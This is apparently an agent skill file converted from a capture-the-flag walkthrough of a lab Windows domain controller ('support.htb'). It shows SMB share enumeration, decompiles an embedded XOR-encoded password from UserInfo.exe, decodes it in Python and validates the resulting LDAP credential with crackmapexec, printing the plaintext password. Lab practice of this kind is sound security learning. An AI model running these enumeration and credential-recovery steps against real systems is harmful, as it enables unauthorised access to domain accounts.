---
id: challenge-walkthrough-0d237b
name: Walkthrough (fced61)
description: 1, Recon port scan: 53/tcp domain 88/tcp kerberos-sec 135/tcp RPC 389/tcp ldap 445/tcp SMB Firstly, we want to check the SMB client, but I’m not able to connect to the three administrative shares without creds. But we can check support-tools I think UserInfo.exe.zip would be useful for us. By unzip it and we need to use dotPeek to decompile it. And this would be useful for us to check the existed password. Whenever I find creds on Windows, I’ll run Bloodhound. Since I don’t have a shell, I’ll use the Python version: ldapsearch will show all the items in the AD, which I can look through: ldapse
category: misc
triggers: [walkthrough, encoding, ctf 11]
tools: [python, smbclient, evil-winrm]
artifacts: [.zip, .key]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-6483a1271736
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec, bloodhound]
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-6483a1271736.json` (`TECH-C7D2B29463404D44`)
**Source validation:** `imported`

## When to use

- Walkthrough
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
crackmapexec smb support.htb

SMB         support.htb     445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:support.htb) (signing:True) (SMBv1:False

crackmapexec smb support.htb --shares
SMB         support.htb     445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:support.htb) (signing:True) (SMBv1:False)
SMB         support.htb     445    DC               [-] Error enumerating shares: STATUS_USER_SESSION_DELETED
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
smbclient -N -L //support.htb

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        NETLOGON        Disk      Logon server share
        support-tools   Disk      support staff tools
        SYSVOL          Disk      Logon server share
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to support.htb failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: smb: \> ls . D 0 Wed Jul 20 13:01:06 2022 .. D 0 Sat May 28 07:18:25 2022 7-ZipPortable_21.07.paf.exe A 2880728 Sat May 28 07:19:19 2022 npp.8.4.1.portable.x64.zip A 5439245 Sat May 28 07:19:55 2022 putty.exe A 1273576 Sat May 28 07:20:06 2022 SysinternalsSuite.zip A 48102161 Sat May 28 07:19:31 2022 UserInfo.exe.zip A 277499 Wed Jul 20 13:01:07 2022 windirstat1_1_2_setup.exe A 79171 Sat May 28 07:20:17 2022 WiresharkPortable64_3.6.5.paf.exe A 44398000 Sat May 28 07:19:43 2022 4026367 blocks of size 4096. 971094 blocks available

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: namespace UserInfo.Services { internal class Protected { private static string enc_password = "0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E"; private static byte[] key = Encoding.ASCII.GetBytes("armando"); public static string getPassword() { byte[] numArray = Convert.FromBase64String(Protected.enc_password); byte[] bytes = numArray; for (int index = 0; index < numArray.Length; ++index) bytes[index] = (byte) ((int) numArray[index] ^ (int) Protected.key[index % Protected.key.Length] ^ 223); return Encoding.Default.GetString(bytes); } } }

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
python3
>>> from base64 import b64decode
>>> from itertools import cycle
>>> pass_b64 = b"0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E"
>>> key = b"armando"
>>> enc = b64decode(pass_b64)
>>> [e^k^223 for e,k in zip(enc, cycle(key))]
[110, 118, 69, 102, 69, 75, 49, 54, 94, 49, 97, 77, 52, 36, 101, 55, 65, 99, 108, 85, 102, 56, 120, 36, 116, 82, 87, 120, 80, 87, 79, 49, 37, 108, 109, 122]
>>> bytearray([e^k^223 for e,k in zip(enc, cycle(key))]).decode()
'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz'
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
crackmapexec smb support.htb -u ldap -p 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz'`

SMB         support.htb     445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:support.htb) (signing:True) (SMBv1:False)
SMB         support.htb     445    DC               [+] support.htb\ldap:nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz
```

## Placeholders to review

`SMB`, `STATUS_USER_SESSION_DELETED`, `ADMIN`, `IPC`, `NETLOGON`, `SYSVOL`, `SMB1`, `NT_STATUS_RESOURCE_NAME_NOT_FOUND`, `U193E`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
